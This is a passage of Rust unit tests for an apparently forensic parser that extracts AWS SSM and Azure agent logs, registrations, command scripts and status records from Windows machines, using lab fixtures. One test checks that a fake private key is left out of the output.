            source(
                r"C:\WindowsAzure\Logs\WaAppAgent.log",
                "[00000006] 2026-12-29T00:12:35.898Z [INFO]  Lab agent starting\r\n   netstat line kept as it is\r\n",
            ),
            SourceFile::from_bytes(r"C:\WindowsAzure\Logs\MonitoringAgent.log", wide),
        ]);
        assert_eq!(entries.len(), 4);
        let ssm = &entries[0];
        assert_eq!(ssm["agent"], "aws_ssm");
        assert_eq!(ssm["level"], "INFO");
        assert_eq!(ssm["time_written"], "2026-12-29 00:11:50.5379");
        assert_eq!(
            ssm["path"],
            r"C:\ProgramData\Amazon\SSM\Logs\amazon-ssm-agent.log"
        );
        let azure = &entries[1];
        assert_eq!(azure["agent"], "azure");
        assert_eq!(azure["component"], "00000006");
        assert_eq!(azure["level"], "INFO");
        assert_eq!(azure["timestamp"], 1798503155898i64);
        assert_eq!(azure["message"], "Lab agent starting");
        assert_eq!(entries[2]["message"], "   netstat line kept as it is");
        assert_eq!(entries[2]["line"], 2);
        let monitor = &entries[3];
        assert_eq!(monitor["component"], "00001111:00002222");
        assert_eq!(monitor["time_written"], "2026/12/29 00:12:33.771");
        assert!(monitor["timestamp"].is_null(), "a local time has no zone");
        assert_eq!(monitor["message"], "Starting lab monitor");
    }

    #[test]
    fn azure_handler_logs_on_an_azure_machine() {
        let rc = r"C:\WindowsAzure\Logs\Plugins\Microsoft.CPlat.Core.RunCommandWindows\1.1.23";
        let entries = read(&[
            source(
                &format!(r"{rc}\CommandExecution.log"),
                "[2026-12-29T13:31:44.123Z] Executing: lab.cmd\r\n######\r\nExecution Output:\r\n",
            ),
            source(
                &format!(r"{rc}\RunCommandExtension.log"),
                "[1234+00000001] [12/29/2026 13:31:44.15] [Info] Command execution finished\r\n",
            ),
        ]);
        assert_eq!(entries.len(), 4);
        assert!(entries
            .iter()
            .all(|e| e["agent"] == "azure" && e["record"] == "log"));
        let ran = &entries[0];
        assert_eq!(ran["time_written"], "2026-12-29T13:31:44.123Z");
        assert_eq!(ran["timestamp"], 1798551104123i64);
        assert_eq!(ran["message"], "Executing: lab.cmd");
        assert_eq!(entries[1]["message"], "######");
        assert!(entries[1]["timestamp"].is_null());
        let handler = &entries[3];
        assert_eq!(handler["component"], "1234+00000001");
        assert_eq!(handler["level"], "Info");
        assert_eq!(handler["message"], "Command execution finished");
    }

    #[test]
    fn what_ssm_keeps_on_windows() {
        let base = r"C:\ProgramData\Amazon\SSM\InstanceData";
        let step = format!(
            r"{base}\mi-0lab\document\orchestration\cmd-1\awsrunPowerShellScript\0.awsrunPowerShellScript"
        );
        let entries = read(&[
            source(
                &format!(r"{base}\registration"),
                r#"{"ManagedInstanceID":"mi-0lab","Region":"us-east-1"}"#,
            ),
            source(
                &format!(r"{base}\Vault\Store\RegistrationKey"),
                r#"{"instanceID":"mi-0lab","privateKey":"made-up-key","region":"us-east-1"}"#,
            ),
            SourceFile::from_bytes(
                format!(r"{step}\_script.ps1"),
                b"\xef\xbb\xbfwhoami\n".to_vec(),
            ),
            source(&format!(r"{step}\stdout"), "lab\\ada\r\n"),
            source(&format!(r"{step}\stdoutConsole"), "lab\\ada\r\n"),
            source(&format!(r"{step}\stderr"), ""),
            source(
                &format!(r"{base}\mi-0lab\session\orchestration\ada-0lab\Standard_Stream\stdout"),
                "",
            ),
        ]);
        let text = Value::Array(entries.clone()).to_string();
        assert!(!text.contains("made-up-key"), "a private key was given");
        let registered: Vec<&Value> = entries
            .iter()
            .filter(|e| e["record"] == "registration")
            .collect();
        assert_eq!(registered.len(), 2);
        assert!(registered
            .iter()
            .all(|e| e["id"] == "mi-0lab" && e["agent"] == "aws_ssm"));
        let command = entries.iter().find(|e| e["record"] == "command").unwrap();
        assert_eq!(command["id"], "cmd-1");
        assert_eq!(
            command["step"],
            "awsrunPowerShellScript/0.awsrunPowerShellScript"
        );
        assert_eq!(command["script"], "whoami\n");
        assert_eq!(command["stdout"], "lab\\ada\r\n");
        assert_eq!(command["content"]["stdoutConsole"], "lab\\ada\r\n");
        assert_eq!(command["path"], format!(r"{step}\_script.ps1"));
        let session = entries.iter().find(|e| e["record"] == "session").unwrap();
        assert_eq!(session["id"], "ada-0lab");
        assert_eq!(session["step"], "Standard_Stream");
        assert_eq!(session["agent"], "aws_ssm");
    }

    #[test]
    fn azure_extensions_where_windows_keeps_them() {
        let cse = r"C:\Packages\Plugins\Microsoft.Compute.CustomScriptExtension\1.10.24";
        let rc = r"C:\Packages\Plugins\microsoft.cplat.core.runcommandhandlerwindows\2.0.23";
        let logs =
            r"C:\ProgramData\GuestConfig\extension_logs\Microsoft.Compute.CustomScriptExtension";
        let status = "\u{feff}[{\"version\":\"1\",\"timestampUTC\":\"2026-12-29T01:53:25Z\",\"status\":{\"name\":\"lab\",\"operation\":\"Command Execution finished\",\"status\":\"success\",\"code\":0,\"formattedMessage\":{\"lang\":\"en-US\",\"message\":\"\"},\"substatus\":[{\"name\":\"StdOut\",\"status\":\"success\",\"formattedMessage\":{\"message\":\"lab\\\\ada\"}},{\"name\":\"StdErr\",\"status\":\"success\",\"formattedMessage\":{\"message\":\"\"}}]}}]";
        let entries = read(&[
            source(
                &format!(r"{cse}\RuntimeSettings\0.settings"),
                r#"{"runtimeSettings":[{"handlerSettings":{"publicSettings":{"commandToExecute":"powershell whoami"}}}]}"#,
            ),
            source(&format!(r"{cse}\status\0.status"), status),
            source(
                &format!(r"{rc}\Downloads\Script_labCommand_0.ps1"),
                "whoami",
            ),
            source(
                &format!(r"{logs}\0a1b_cmd_execution_0_1000041_stdout.txt"),
                "handler wrapper line",
            ),
            source(
                &format!(r"{logs}\0a1b_cmd_execution_0_1000041_stderr.txt"),
                "",
            ),
            source(
                &format!(r"{logs}\CustomScriptHandler.log"),
                "[6048+00000001] [12/29/2026 01:53:21.07] [INFO] Lab handler started\r\n",
            ),
        ]);
        let one = |record: &str| entries.iter().find(|e| e["record"] == record).unwrap();
        let settings = one("settings");
        assert_eq!(settings["agent"], "azure");
        assert_eq!(settings["id"], "0");
        assert_eq!(
            settings["step"],
            "Microsoft.Compute.CustomScriptExtension/1.10.24"
        );
        let reported = one("status");
        assert_eq!(reported["status"], "success");
        assert_eq!(reported["stdout"], "lab\\ada");
        assert_eq!(reported["timestamp"], 1798509205000i64);
        let commands: Vec<&Value> = entries
            .iter()
            .filter(|e| e["record"] == "command")
            .collect();
        assert_eq!(commands.len(), 2);
        let script = commands.iter().find(|e| e["script"] == "whoami").unwrap();
        assert_eq!(script["id"], "labCommand_0");
        assert_eq!(
            script["step"],
            "microsoft.cplat.core.runcommandhandlerwindows/2.0.23"
        );
        let output = commands
            .iter()
            .find(|e| e["stdout"] == "handler wrapper line")
            .unwrap();
        assert_eq!(output["id"], "0");
        assert_eq!(output["step"], "Microsoft.Compute.CustomScriptExtension");
        let line = one("log");
        assert_eq!(line["component"], "6048+00000001");
        assert_eq!(line["time_written"], "12/29/2026 01:53:21.07");
        assert!(line["timestamp"].is_null());
        assert_eq!(line["level"], "INFO");
        assert_eq!(line["message"], "Lab handler started");
    }
}
